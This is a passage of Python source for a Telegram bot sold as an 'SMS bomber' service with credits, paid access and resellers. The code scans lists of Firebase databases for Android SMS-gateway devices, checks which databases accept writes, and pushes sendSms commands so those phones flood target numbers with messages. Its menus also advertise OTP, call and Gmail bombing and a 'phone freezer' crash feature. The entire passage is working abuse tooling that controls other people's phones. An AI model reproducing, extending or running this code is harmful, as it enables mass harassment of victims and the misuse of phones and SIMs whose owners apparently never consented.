            if not allow_protected and (norm in protected_nums or digits in protected_nums or ("+" + digits) in protected_nums):
                continue
            if norm not in seen:
                seen.add(norm)
                total_valid += 1
                if len(numbers) < limit:
                    numbers.append(norm)
    return numbers, total_valid

async def extract_numbers_from_message(msg: Message, protected_nums: dict = None, allow_protected: bool = False, limit: int = MAX_BULK_NUMBERS) -> tuple[list[str], int]:
    """Extract phone numbers from either a text message or a .txt/.csv document."""
    raw_text = ""
    if msg.document:
        fname = (msg.document.file_name or "").lower()
        if fname and not any(fname.endswith(ext) for ext in (".txt", ".csv", ".log")):
            return [], -1  # Unsupported file type
        buf = io.BytesIO()
        await msg.bot.download(msg.document, destination=buf)
        raw_bytes = buf.getvalue()
        try:
            raw_text = raw_bytes.decode("utf-8", errors="ignore")
        except Exception:
            raw_text = raw_bytes.decode("latin-1", errors="ignore")
    elif msg.text:
        raw_text = msg.text
    elif msg.caption:
        raw_text = msg.caption
    return parse_bulk_numbers(raw_text, protected_nums=protected_nums, allow_protected=allow_protected, limit=limit)

def speed_kb(prefix: str) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [
            btn("ғᴀsᴛ", f"{prefix}:speed:fast", EMOJI_ROCKET, "🚀", style="success"),
            btn("ᴍᴇᴅɪᴜᴍ", f"{prefix}:speed:medium", EMOJI_STAR, "⚡", style="primary"),
            btn("sʟᴏᴡ", f"{prefix}:speed:slow", EMOJI_PHONE, "🐢", style="primary")
        ],
        [btn("ᴄᴀɴᴄᴇʟ", f"{prefix}:home", EMOJI_CROSS, "❌", style="danger")]
    ])

def progress_bar(current: int, total: int, width: int = 12) -> str:
    if total <= 0:
        return "▱" * width
    filled = min(width, int(width * current / total))
    return "▰" * filled + "▱" * (width - filled)

def progress_text(sent: int, failed: int, total: int, credits: int = None, speed_label: str = "⚡ MEDIUM") -> str:
    bar = progress_bar(sent + failed, total)
    percent = int(((sent + failed) / total) * 100) if total > 0 else 0
    credit_line = f"\n💳 <b>Credits Left</b> » <b>{credits}</b>" if credits is not None else ""
    # Animated fire row based on percent
    fire_row = "🔥" * max(1, min(10, percent // 10))
    lines = [
        f"💣 <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b> — 🚀 𝗕𝗟𝗔𝗦𝗧𝗜𝗡𝗚...",
        f"<code>{'━'*28}</code>",
        f"⚡ <b>Speed</b>    » <b>{speed_label}</b>",
        f"📊 <b>Progress</b> » <code>[{bar}]</code> <b>{percent}%</b>",
        f"🔥 <b>Power</b>    » <code>{fire_row}</code>",
        f"<code>{'━'*28}</code>",
        f"✅ <b>Sent</b>    » <b>{sent}</b> SMS 📨",
        f"❌ <b>Failed</b>  » <b>{failed}</b>",
        f"🎯 <b>Done</b>    » <b>{sent + failed}</b> / <b>{total}</b>",
        credit_line,
        f"<code>{'━'*28}</code>",
        "🛑 <i>Tap Stop anytime to cancel</i>"
    ]
    return "\n".join(lines)

def stop_send_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(inline_keyboard=[
        [btn("sᴛᴏᴘ sᴇɴᴅɪɴɢ", "user:stop_send", EMOJI_CROSS, "🛑", style="danger")]
    ])

def mask_number(number: str) -> str:
    if len(number) <= 4:
        return number
    return number[:2] + "******" + number[-4:]

def get_scan_status() -> str:
    global SCAN_STATUS, CACHED_DEVICES, LAST_SCAN_TIME, SCANNING_IN_PROGRESS

    if CACHED_DEVICES:
        device_count = len(CACHED_DEVICES)
        writable_count = sum(1 for dv in CACHED_DEVICES if dv.get("writable"))
        time_diff = time.time() - LAST_SCAN_TIME
        sync_tag = " 🔄" if SCANNING_IN_PROGRESS else ""
        wr_tag = f" ({writable_count} ᴡʀɪᴛᴇ)" if writable_count else ""
        if time_diff < 120:
            return f"{em(EMOJI_CHECK, '🟢')} {device_count} ᴅᴇᴠɪᴄᴇs{wr_tag}{sync_tag}"
        elif time_diff < 300:
            return f"{em(EMOJI_WARNING, '🟡')} {device_count} ᴅᴇᴠɪᴄᴇs ({int(time_diff/60)}ᴍ ᴏʟᴅ){sync_tag}"
        else:
            return f"{em(EMOJI_CROSS, '🔴')} {device_count} ᴅᴇᴠɪᴄᴇs ({int(time_diff/60)}ᴍ ᴏʟᴅ){sync_tag}"

    if SCANNING_IN_PROGRESS:
        return f"{em(EMOJI_WARNING, '⏳')} sᴄᴀɴɴɪɴɢ..."

    return f"{em(EMOJI_CROSS, '🔴')} ɴᴏ ᴅᴇᴠɪᴄᴇs"

async def background_firebase_scanner(bot: Bot):
    """ULTRA FAST resilient background scanner — runs every 15s, never drops live devices on transient lag."""
    global CACHED_DEVICES, LAST_SCAN_TIME, SCANNING_IN_PROGRESS, SCAN_STATUS, DEVICE_HEALTH_LOG

    log.info("⚡ ULTRA Background Firebase Scanner STARTED (15s interval)")
    first_scan_done = False
    consecutive_empty = 0

    while True:
        async with SCAN_LOCK:
            if SCANNING_IN_PROGRESS:
                await asyncio.sleep(2)
                continue
            SCANNING_IN_PROGRESS = True

        if not CACHED_DEVICES:
            SCAN_STATUS = f"{em(EMOJI_WARNING, '🔍')} ꜱᴄᴀɴɴɪɴɢ..."
        start_scan = time.time()

        try:
            d = load()
            fbs = d.get("firebases", [])

            if not fbs:
                SCAN_STATUS = f"{em(EMOJI_WARNING, '⚠️')} ɴᴏ ғɪʀᴇʙᴀsᴇ ᴅʙs"
                CACHED_DEVICES = []
                LAST_FB_DEVICES.clear()
                LAST_FB_SEEN.clear()
                async with SCAN_LOCK:
                    SCANNING_IN_PROGRESS = False
                await asyncio.sleep(_BACKGROUND_SCAN_INTERVAL)
                continue

            devices = await get_all_online_devices(d)
            scan_duration = time.time() - start_scan

            if devices:
                consecutive_empty = 0
                CACHED_DEVICES = devices
                LAST_SCAN_TIME = time.time()
            else:
                consecutive_empty += 1
                # Immediately clear dead-FB cache if a full scan saw 0 devices so next scan retries all DBs
                DEAD_FB_CACHE.clear()
                FB_FAIL_STREAK.clear()
                if not CACHED_DEVICES or consecutive_empty >= 5:
                    CACHED_DEVICES = []
                else:
                    log.warning(f"[SCAN] Empty scan #{consecutive_empty} — keeping {len(CACHED_DEVICES)} cached devices")

            active_devs = CACHED_DEVICES
            for fb in fbs:
                fb_id = fb["id"]
                fb_online = sum(1 for dv in active_devs if dv["fb_id"] == fb_id)
                FB_DEVICE_COUNTS[fb_id] = {
                    "label": fb.get("label", fb["url"][:30]),
                    "online": fb_online,
                    "last_update": int(time.time())
                }

            current_fb_ids = {fb["id"] for fb in fbs}
            for stale in [k for k in FB_DEVICE_COUNTS if k not in current_fb_ids]:
                FB_DEVICE_COUNTS.pop(stale, None)

            DEVICE_HEALTH_LOG.append({
                "timestamp": int(time.time()),
                "devices_found": len(active_devs),
                "dbs_scanned": len(fbs),
                "duration_sec": round(scan_duration, 2),
                "status": "healthy" if active_devs else "no_devices"
            })
            if len(DEVICE_HEALTH_LOG) > 100:
                DEVICE_HEALTH_LOG = DEVICE_HEALTH_LOG[-100:]

            if active_devs:
                SCAN_STATUS = (
                    f"{em(EMOJI_CHECK, '🟢')} {len(active_devs)} ᴅᴇᴠɪᴄᴇs "
                    f"| {len(fbs)} ᴅʙs | {scan_duration:.1f}s"
                )
                log.info(f"[SCAN] {len(active_devs)} devices | {len(fbs)} DBs | {scan_duration:.1f}s")

                if not first_scan_done:
                    try:
                        await bot.send_message(
                            MAIN_OWNER,
                            f"⚡ <b>𝐁𝐑𝐈𝐉𝐄𝐒𝐇 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑</b> — Scanner Active\n"
                            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                            f"📡 <b>Devices Online:</b> <b>{len(active_devs)}</b>\n"
                            f"🔥 <b>Firebase DBs:</b> <b>{len(fbs)}</b>\n"
                            f"⏱ <b>Scan Time:</b> <b>{scan_duration:.1f}s</b>\n"
                            f"🔄 <b>Interval:</b> Every <b>15 seconds</b>\n"
                            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                            f"🚀 <i>ULTRA engine running!</i>",
                            parse_mode="HTML"
                        )
                    except Exception as e:
                        log.warning(f"Owner notify: {e}")
                    first_scan_done = True
            else:
                SCAN_STATUS = f"{em(EMOJI_CROSS, '🔴')} ɴᴏ ᴅᴇᴠɪᴄᴇs | {len(fbs)} ᴅʙs | {scan_duration:.1f}s"
                log.info(f"[SCAN] 0 devices | {len(fbs)} DBs | {scan_duration:.1f}s")

        except Exception as e:
            SCAN_STATUS = f"{em(EMOJI_CROSS, '❌')} ᴇʀʀᴏʀ: {str(e)[:30]}"
            log.error(f"[SCAN] Error: {e}")
        finally:
            async with SCAN_LOCK:
                SCANNING_IN_PROGRESS = False

        await asyncio.sleep(_BACKGROUND_SCAN_INTERVAL)


def get_cached_devices() -> list:
    return CACHED_DEVICES

async def ensure_online_devices(d: dict) -> list:
    """Return cached online devices immediately, wait briefly if scan active, or trigger fresh scan."""
    global CACHED_DEVICES, LAST_SCAN_TIME
    if CACHED_DEVICES:
        return CACHED_DEVICES
    if SCANNING_IN_PROGRESS:
        for _ in range(12):
            await asyncio.sleep(0.5)
            if CACHED_DEVICES:
                return CACHED_DEVICES
            if not SCANNING_IN_PROGRESS:
                break
    DEAD_FB_CACHE.clear()
    FB_FAIL_STREAK.clear()
    devs = await get_all_online_devices(d)
    if devs:
        CACHED_DEVICES = devs
        LAST_SCAN_TIME = time.time()
    return CACHED_DEVICES or devs

async def fb_get(base_url: str, path: str) -> dict:
    url = base_url.rstrip("/") + path
    try:
        connector = aiohttp.TCPConnector(ssl=_SSL_CTX)
        async with aiohttp.ClientSession(connector=connector) as s:
            async with s.get(url, timeout=aiohttp.ClientTimeout(total=4), ssl=_SSL_CTX) as r:
                if r.status == 200:
                    txt = (await r.text()).strip()
                    if txt == "null" or not txt:
                        return {}
                    return json.loads(txt)
    except Exception as e:
        log.warning(f"fb_get {url}: {e}")
    return {}

async def fb_put(base_url: str, path: str, payload: dict) -> bool:
    url = base_url.rstrip("/") + path
    for attempt in range(3):
        try:
            connector = aiohttp.TCPConnector(ssl=_SSL_CTX)
            async with aiohttp.ClientSession(connector=connector) as s:
                async with s.put(url, json=payload, timeout=aiohttp.ClientTimeout(total=4), ssl=_SSL_CTX) as r:
                    await r.read()
                    if 200 <= r.status < 300:
                        return True
        except Exception as e:
            log.warning(f"fb_put attempt {attempt+1}: {e}")
        await asyncio.sleep(0.3 * (attempt + 1))
    return False

def device_is_online(device_data: dict) -> bool:
    if not isinstance(device_data, dict):
        return False
    # 1. Explicit online flags
    if any([
        device_data.get("isOnline"),
        device_data.get("online"),
        device_data.get("connected"),
        device_data.get("status") in ("online", "active", True, 1)
    ]):
        return True
    # 2. Heartbeat ping presence
    if "ping" in device_data:
        return True
    # 3. Real Android SMS gateway APK structures
    if any(k in device_data for k in ("sims", "deviceId", "deviceName", "model", "modelName", "action", "webhookEvent", "sendSms", "send_sms", "commands")):
        return True
    return False

async def get_all_online_devices(d: dict) -> list:
    """
    RESILIENT ULTRA FAST scanner:
    - Uses certifi SSL context and high concurrency (200 FB DBs, 600 devices).
    - Never blacklists live DBs for 15 minutes on a transient timeout.
    - Retains per-FB devices for up to 180s on transient timeout so count never drops to 0.
    - Prioritizes write-verified DBs at the front of the device list.
    """
    fbs = d.get("firebases", [])
    if not fbs:
        return []

    now_ts = time.time()
    results = []
    results_lock = asyncio.Lock()
    current_fb_ids = {fb["id"] for fb in fbs}

    global CACHED_DEVICES
    for stale_id in [k for k in LAST_FB_DEVICES if k not in current_fb_ids]:
        LAST_FB_DEVICES.pop(stale_id, None)
        LAST_FB_SEEN.pop(stale_id, None)

    _dev_sem = asyncio.Semaphore(180)
    connector = aiohttp.TCPConnector(
        limit=400,
        limit_per_host=0,
        ssl=_SSL_CTX,
        enable_cleanup_closed=True,
        ttl_dns_cache=600,
    )

    async with aiohttp.ClientSession(connector=connector) as sess:

        async def _check_fb_writable(fb: dict) -> bool:
            fb_id = fb["id"]
            cached = FB_WRITE_CACHE.get(fb_id)
            if cached and cached[1] > now_ts:
                return cached[0]
            test_url = fb["url"].rstrip("/") + "/clients/__test_ping__/webhookEvent/sendSms.json"
            payload = {"from": 0, "to": "test", "message": "ping", "isSended": False, "timestamp": int(now_ts)}
            ok = False
            try:
                async with sess.put(test_url, json=payload, timeout=aiohttp.ClientTimeout(total=3.0, connect=1.5), ssl=_SSL_CTX) as wr:
                    await wr.read()
                    ok = (200 <= wr.status < 300)
            except Exception:
                ok = False
            FB_WRITE_CACHE[fb_id] = (ok, now_ts + (600 if ok else 180))
            return ok

        async def fetch_device(fb: dict, dev_id: str, writable: bool, fb_list: list):
            if dev_id.startswith("__test") or dev_id.lower() == "test":
                return
            url = fb["url"].rstrip("/") + f"/clients/{dev_id}.json"
            try:
                async with _dev_sem:
                    async with sess.get(url, timeout=aiohttp.ClientTimeout(total=5.0, connect=2.0), ssl=_SSL_CTX) as r:
                        if r.status != 200:
                            return
                        txt = (await r.text()).strip()
                        if not txt or txt == "null":
                            return
                        dev_data = json.loads(txt)
                        if isinstance(dev_data, dict) and device_is_online(dev_data):
                            name = dev_data.get("deviceName") or dev_data.get("name") or dev_id[:16]
                            sims = dev_data.get("sims", [])
                            dev_entry = {
                                "fb_id": fb["id"],
                                "fb_url": fb["url"],
                                "fb_label": fb.get("label", fb["url"][:30]),
                                "dev_id": dev_id,
                                "dev_name": name,
                                "sims": sims,
                                "writable": writable,
                            }
                            fb_list.append(dev_entry)
            except Exception:
                pass

        async def fetch_firebase(fb: dict):
            fb_id = fb["id"]
            dead_until = DEAD_FB_CACHE.get(fb_id, 0)
            if dead_until > time.time():
                # Keep recently seen devices during short backoff
                if fb_id in LAST_FB_DEVICES and (now_ts - LAST_FB_SEEN.get(fb_id, 0)) < 180:
                    async with results_lock:
                        results.extend(LAST_FB_DEVICES[fb_id])
                return

            full_url = fb["url"].rstrip("/") + "/clients.json?orderBy=%22%24key%22&limitToFirst=2500"
            try:
                async with sess.get(full_url, timeout=aiohttp.ClientTimeout(total=9.0, connect=2.0), ssl=_SSL_CTX) as r:
                    if r.status in (401, 403, 404):
                        DEAD_FB_CACHE[fb_id] = time.time() + 120  # short 2m retry
                        return
                    if r.status != 200:
                        streak = FB_FAIL_STREAK.get(fb_id, 0) + 1
                        FB_FAIL_STREAK[fb_id] = streak
                        if streak >= 3:
                            DEAD_FB_CACHE[fb_id] = time.time() + 45
                        if fb_id in LAST_FB_DEVICES and (now_ts - LAST_FB_SEEN.get(fb_id, 0)) < 180:
                            async with results_lock:
                                results.extend(LAST_FB_DEVICES[fb_id])
                        return
                    txt = (await r.text()).strip()
                    FB_FAIL_STREAK[fb_id] = 0
                    if not txt or txt == "null":
                        LAST_FB_DEVICES.pop(fb_id, None)
                        return
                    clients = json.loads(txt)
                    if not isinstance(clients, dict) or not clients:
                        LAST_FB_DEVICES.pop(fb_id, None)
                        return

                    writable = await _check_fb_writable(fb)
                    fb_devs = []
                    for dev_id, dev_data in clients.items():
                        if not isinstance(dev_id, str) or dev_id.startswith("__test") or dev_id.lower() == "test":
                            continue
                        if isinstance(dev_data, dict) and device_is_online(dev_data):
                            name = dev_data.get("deviceName") or dev_data.get("name") or dev_id[:16]
                            fb_devs.append({
                                "fb_id": fb_id,
                                "fb_url": fb["url"],
                                "fb_label": fb.get("label", fb["url"][:30]),
                                "dev_id": dev_id,
                                "dev_name": name,
                                "sims": dev_data.get("sims", []),
                                "writable": writable,
                            })
                    if fb_devs:
                        LAST_FB_DEVICES[fb_id] = fb_devs
                        LAST_FB_SEEN[fb_id] = time.time()
                        async with results_lock:
                            results.extend(fb_devs)
                    elif fb_id in LAST_FB_DEVICES and (now_ts - LAST_FB_SEEN.get(fb_id, 0)) < 90:
                        async with results_lock:
                            results.extend(LAST_FB_DEVICES[fb_id])
            except Exception as e:
                streak = FB_FAIL_STREAK.get(fb_id, 0) + 1
                FB_FAIL_STREAK[fb_id] = streak
                if streak >= 3:
                    DEAD_FB_CACHE[fb_id] = time.time() + 45
                if fb_id in LAST_FB_DEVICES and (now_ts - LAST_FB_SEEN.get(fb_id, 0)) < 180:
                    async with results_lock:
                        results.extend(LAST_FB_DEVICES[fb_id])
                log.debug(f"FB scan {fb.get('label','?')}: {e}")

        fb_sem = asyncio.Semaphore(45)
        _dbg_done = {"n": 0}
        log.info(f"[SCAN] scanning {len(fbs)} DBs ...")
        async def _bounded_fb(fb):
            async with fb_sem:
                _t0 = time.time()
                try:
                    await asyncio.wait_for(fetch_firebase(fb), timeout=25)
                finally:
                    _dbg_done["n"] += 1
                    _dt = time.time() - _t0
                    if _dbg_done["n"] % 200 == 0:
                        log.info(f"[SCAN] progress {_dbg_done['n']}/{len(fbs)} (last {fb.get('label','?')[:20]} took {_dt:.1f}s)")
                    elif _dt > 6:
                        log.warning(f"[SCAN] slow DB {fb.get('label','?')[:24]} took {_dt:.1f}s")
        await asyncio.gather(*[_bounded_fb(fb) for fb in fbs], return_exceptions=True)

    # Sort write-verified devices FIRST so blasts immediately hit working DBs
    results.sort(key=lambda dv: 0 if dv.get("writable") else 1)
    return results

async def send_sms_via_device(fb_url: str, dev_id: str, sim_slot: int, to: str, message: str) -> bool:
    clean_num = to.strip().replace("+", "")
    to_clean = to.strip()
    msg_clean = message.strip()
    ts = int(time.time())
    p1 = fb_put(
        fb_url,
        f"/clients/{dev_id}/webhookEvent/sendSms.json",
        {
            "from": sim_slot,
            "sim": sim_slot,
            "to": to_clean,
            "address": to_clean,
            "message": msg_clean,
            "body": msg_clean,
            "action": "send_sms",
            "command": "sendSMS",
            "isSended": False,
            "timestamp": ts
        }
    )
    p2 = fb_put(
        fb_url,
        f"/clients/{dev_id}/action.json",
        {
            "action": "send_sms",
            "address": to_clean,
            "cleanNumber": clean_num,
            "cleanPhone": clean_num,
            "destination": to_clean,
            "body": msg_clean,
            "message": msg_clean,
            "command": "sendSMS",
            "commands": "sendSMS",
            "channel": "sms",
            "sim": sim_slot,
            "timestamp": ts
        }
    )
    r1, r2 = await asyncio.gather(p1, p2, return_exceptions=True)
    return (r1 is True) or (r2 is True)

async def check_membership(bot: Bot, uid: int, channel_id: str) -> bool:
    try:
        chat_id = int(str(channel_id).strip())
        member = await bot.get_chat_member(chat_id, uid)
        return member.status in ("member", "administrator", "creator")
    except Exception as e:
        log.error(f"Force Join check failed for channel {channel_id}: {e}")
        return False

_JOIN_CACHE: dict = {}
_JOIN_TTL = 240  # membership 4 min tak cache — har tap pe Telegram call nahi

async def user_joined_all(bot: Bot, uid: int, d: dict) -> tuple[bool, list]:
    if is_owner(uid, d):
        return True, []

    fj = d.get("force_join", {})
    if not fj.get("enabled", False):
        return True, []

    channels = [ch for ch in fj.get("channels", []) if ch.get("required", True)]
    if not channels:
        return True, []

    key = (uid, tuple(str(ch.get("id")) for ch in channels))
    now = time.time()
    hit = _JOIN_CACHE.get(key)
    if hit and hit[0] > now:
        return hit[1], hit[2]

    # parallel check — sequential nahi
    oks = await asyncio.gather(*[check_membership(bot, uid, ch["id"]) for ch in channels],
                               return_exceptions=True)
    missing = [ch for ch, ok in zip(channels, oks) if ok is not True]
    joined = not missing
    if len(_JOIN_CACHE) > 3000:
        _JOIN_CACHE.clear()
    _JOIN_CACHE[key] = (now + _JOIN_TTL, joined, missing)
    return joined, missing

def force_join_text(missing: list) -> str:
    lines = [
        "🔐 <b>𝗝𝗢𝗜𝗡 𝗥𝗘𝗤𝗨𝗜𝗥𝗘𝗗</b>",
        "<code>────────────────────────────</code>",
        "<blockquote>Bot use karne ke liye pehle neeche diye channels join karo. Join ke baad <b>CHECK</b> dabao.</blockquote>",
        "",
        "📢 <b>𝗖𝗛𝗔𝗡𝗡𝗘𝗟𝗦</b>",
    ]
    for ch in missing:
        lines.append(f"  ▫️ <a href='{ch['link']}'>{ch.get('title', 'Channel')}</a>")
    lines.append("")
    lines.append(f"<i>✅ Join ke baad /start karo ya CHECK dabao.</i>")
    return "\n".join(lines)

def force_join_kb(missing: list) -> InlineKeyboardMarkup:
    rows = []
    for ch in missing:
        rows.append([btn_url(f"ᴊᴏɪɴ {ch.get('title', 'Channel')}", ch["link"], EMOJI_BELL, "🔗", style="primary")])
    rows.append([btn("ᴄʜᴇᴄᴋ ᴊᴏɪɴᴇᴅ", "fj:check", EMOJI_CHECK, "✅", style="success")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

def fmt_time(ts: int) -> str:
    return datetime.fromtimestamp(ts).strftime("%d/%m/%Y %H:%M")

def fmt_duration(seconds: int) -> str:
    if seconds < 60:
        return f"{seconds}s"
    return f"{seconds // 60}m {seconds % 60}s"

def owner_panel_text(d: dict) -> str:
    fbs = d.get("firebases", [])
    owners = d.get("owners", [])
    admins = d.get("admins", [])
    users = d.get("users", {})
    stats = d.get("stats", {})
    resellers = d.get("resellers", {})
    mode = "🟢 FREE ALL" if d.get("free_mode") else "🔒 PAID ACCESS"
    fj = d.get("force_join", {})
    fj_status = "🟢 ON" if fj.get("enabled") else "🔴 OFF"
    active_sessions = len([s for s in USER_SESSIONS.values() if s.task and not s.task.done()])
    scan_info = get_scan_status()
    online_devs = len(get_cached_devices())
    user_access = d.get("user_access", {})
    now_ts = int(time.time())
    active_access_count = sum(1 for exp in user_access.values() if exp > now_ts)

    table = ui_table([
        ("📡 Devices", f"{online_devs:,} 🟢"),
        ("🔥 Firebase DBs", f"{len(fbs):,}"),
        ("🚀 Live Blasts", f"{active_sessions}"),
        ("👥 Users", f"{len(users):,}"),
        ("⏳ Paid Subs", f"{active_access_count}"),
        ("🛡 Admins", f"{len(admins)}"),
        ("👑 Owners", f"{len(owners)} / 6"),
        ("🤖 Resellers", f"{len(resellers)} bots"),
        ("✅ Delivered", f"{stats.get('total_sent', 0):,}"),
        ("❌ Failed", f"{stats.get('total_failed', 0):,}"),
    ])

    return (
        f"💣 <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b>  {ui_spark()}\n"
        f"👑 <b>𝗠𝗔𝗜𝗡𝗙𝗥𝗔𝗠𝗘 — 𝗢𝗪𝗡𝗘𝗥 𝗥𝗢𝗢𝗠</b>\n\n"
        f"<blockquote>⚡ Engine <b>HYPER 1500x</b>  •  🔥 <b>{len(fbs):,}</b> DBs  •  🚀 <b>{active_sessions}</b> live blasts</blockquote>\n\n"
        f"📊 <b>𝗟𝗜𝗩𝗘 𝗠𝗘𝗧𝗥𝗜𝗖𝗦</b>\n"
        f"{table}\n\n"
        f"⚙️ <b>𝗦𝗪𝗜𝗧𝗖𝗛𝗘𝗦</b>\n"
        f"  ◉ Access Mode ▸ {mode}\n"
        f"  ◉ Force Join  ▸ {fj_status}\n"
        f"  ◉ Scanner     ▸ {scan_info}\n\n"
        f"<i>👇 Control room se command chuno</i>"
    )

def admin_panel_text(d: dict) -> str:
    users = d.get("users", {})
    stats = d.get("stats", {})
    banned = d.get("banned", [])
    mode = "🟢 FREE ALL" if d.get("free_mode") else "🔒 PAID ACCESS"
    active_sessions = len([s for s in USER_SESSIONS.values() if s.task and not s.task.done()])
    scan_info = get_scan_status()
    user_access = d.get("user_access", {})
    now_ts = int(time.time())
    active_access_count = sum(1 for exp in user_access.values() if exp > now_ts)

    table = ui_table([
        ("🚀 Live Blasts", f"{active_sessions}"),
        ("📡 Devices", f"{len(get_cached_devices()):,} 🟢"),
        ("🔥 Firebase DBs", f"{len(d.get('firebases', [])):,}"),
        ("👥 Users", f"{len(users):,}"),
        ("⏳ Paid Subs", f"{active_access_count}"),
        ("🚫 Banned", f"{len(banned)}"),
        ("✅ Delivered", f"{stats.get('total_sent', 0):,}"),
        ("❌ Failed", f"{stats.get('total_failed', 0):,}"),
    ])

    return (
        f"🛡 <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b>  {ui_spark()}\n"
        f"🎖 <b>𝗢𝗣𝗘𝗥𝗔𝗧𝗢𝗥 𝗖𝗢𝗡𝗦𝗢𝗟𝗘</b>\n\n"
        f"<blockquote>⚡ Unit ready  •  🔥 <b>{len(d.get('firebases', [])):,}</b> DBs  •  🚀 <b>{active_sessions}</b> live blasts</blockquote>\n\n"
        f"📊 <b>𝗨𝗡𝗜𝗧 𝗠𝗘𝗧𝗥𝗜𝗖𝗦</b>\n"
        f"{table}\n\n"
        f"⚙️ <b>𝗦𝗪𝗜𝗧𝗖𝗛𝗘𝗦</b>\n"
        f"  ◉ Access Mode ▸ {mode}\n"
        f"  ◉ Scanner     ▸ {scan_info}\n\n"
        f"<i>👇 Panel se command chuno</i>"
    )

def user_home_text(uid: int, d: dict) -> str:
    udata = d["users"].get(str(uid), {})
    fbs = d.get("firebases", [])
    credits = udata.get("credits", 0)
    scan_info = get_scan_status()
    online_devs = len(get_cached_devices())
    exp = get_user_expiry(uid, d)
    now_ts = int(time.time())
    if is_admin(uid, d):
        exp_info = "♛ LIFETIME (ADMIN)"
    elif exp > now_ts:
        exp_info = f"🟢 {fmt_duration_left(exp)} left"
    elif exp > 0:
        exp_info = "🔴 EXPIRED"
    elif d.get("free_mode"):
        exp_info = "🎁 FREE MODE"
    else:
        exp_info = "🔒 NO ACCESS"

    name = _esc(udata.get("name", "BOMBER"))
    table = ui_table([
        ("🪪 User ID", uid),
        ("👑 Rank", role_tag(uid, d)),
        ("⏳ Status", exp_info),
        ("💰 Credits", f"{credits:,}"),
        ("📊 Uses", f"{udata.get('uses', 0):,} SMS"),
        ("📡 Devices", f"{online_devs:,} online"),
        ("🔥 DBs", f"{len(fbs):,}"),
        ("💥 Bulk Cap", f"{MAX_BULK_NUMBERS:,}"),
    ])

    return (
        f"💣 <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b>  {ui_spark()}\n"
        f"💎 <b>𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗦𝗠𝗦 𝗔𝗥𝗦𝗘𝗡𝗔𝗟</b>\n\n"
        f"<blockquote>👋 <b>HELLO {name}</b> — WELCOME TO 𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</blockquote>\n\n"
        f"🔐 <b>𝗬𝗢𝗨𝗥 𝗔𝗖𝗖𝗘𝗦𝗦 𝗞𝗘𝗬</b>\n"
        f"{table}\n\n"
        f"⚡ <b>𝗘𝗡𝗚𝗜𝗡𝗘</b> ▸ 🟢 {scan_info}\n"
        f"🧨 <b>𝗙𝗥𝗘𝗘𝗭𝗘𝗥</b> ▸ ☠️ 𝗠𝗢𝗕 𝗖𝗥𝗔𝗦𝗛 • 📲 {online_devs:,} SIMs READY\n"
        f"🔥 <b>𝗠𝗢𝗗𝗘</b>   ▸ <b>5× HIT / DEVICE</b>  •  ⚡ 𝗡𝗢𝗡-𝗦𝗧𝗢𝗣\n\n"
        f"<i>👇 Apna blast launch karo</i>"
    )

def _sec(label: str) -> InlineKeyboardButton:
    return InlineKeyboardButton(text=label, callback_data="noop")


def owner_kb(d: dict) -> InlineKeyboardMarkup:
    mode_btn = ("🔴 ᴅɪsᴀʙʟᴇ ғʀᴇᴇ", "owner:free:off", "danger") if d.get("free_mode") else ("🟢 ᴇɴᴀʙʟᴇ ғʀᴇᴇ", "owner:free:on", "success")
    return InlineKeyboardMarkup(inline_keyboard=[
        [_sec("⚡ 𝗕𝗟𝗔𝗦𝗧 𝗭𝗢𝗡𝗘 ⚡")],
        [InlineKeyboardButton(text="💣 Sɪɴɢʟᴇ Bʟᴀsᴛ", callback_data="owner:send", style="success"), InlineKeyboardButton(text="💥 Hʏᴘᴇʀ Bᴜʟᴋ", callback_data="owner:bulk_blast", style="success")],
        [InlineKeyboardButton(text="💥 OTP Bᴏᴍʙᴇʀ", callback_data="bomb:otp", style="primary"), InlineKeyboardButton(text="📞 Cᴀʟʟ Bᴏᴍʙᴇʀ", callback_data="bomb:call", style="primary")],
        [InlineKeyboardButton(text="📧 Gᴍᴀɪʟ Bᴏᴍʙᴇʀ", callback_data="bomb:gmail", style="primary")],
        [InlineKeyboardButton(text="🧨 Mᴏʙ Cʀᴀꜱʜ ▸ Pʜᴏɴᴇ Fʀᴇᴇᴢᴇʀ", callback_data="crash:open", style="danger")],
        [_sec("👑 𝗧𝗘𝗔𝗠 & 𝗔𝗖𝗖𝗘𝗦𝗦 👑")],
        [InlineKeyboardButton(text="⏳ Usᴇʀ Aᴄᴄᴇss", callback_data="owner:access:menu", style="primary"), InlineKeyboardButton(text="👑 Sᴜᴘᴇʀ Aᴅᴍɪɴs", callback_data="owner:owners:menu", style="primary")],
        [InlineKeyboardButton(text="🛡 Aᴅᴍɪɴ Pᴏᴏʟ", callback_data="owner:admins:menu", style="primary"), InlineKeyboardButton(text="👥 Usᴇʀ Lɪsᴛ", callback_data="owner:users:list", style="primary")],
        [_sec("🌐 𝗗𝗔𝗧𝗔 & 𝗠𝗘𝗗𝗜𝗔 🌐")],
        [InlineKeyboardButton(text="🔥 Fɪʀᴇʙᴀsᴇ DB", callback_data="owner:fb:menu", style="primary"), InlineKeyboardButton(text="📹 Vɪᴅᴇᴏ Vᴀᴜʟᴛ", callback_data="owner:videos:menu", style="primary")],
        [InlineKeyboardButton(text="📊 Lɪᴠᴇ Sᴛᴀᴛs", callback_data="owner:stats", style="primary"), InlineKeyboardButton(text="📢 Bʀᴏᴀᴅᴄᴀsᴛ", callback_data="owner:broadcast", style="primary")],
        [_sec("💰 𝗪𝗔𝗟𝗟𝗘𝗧 💰")],
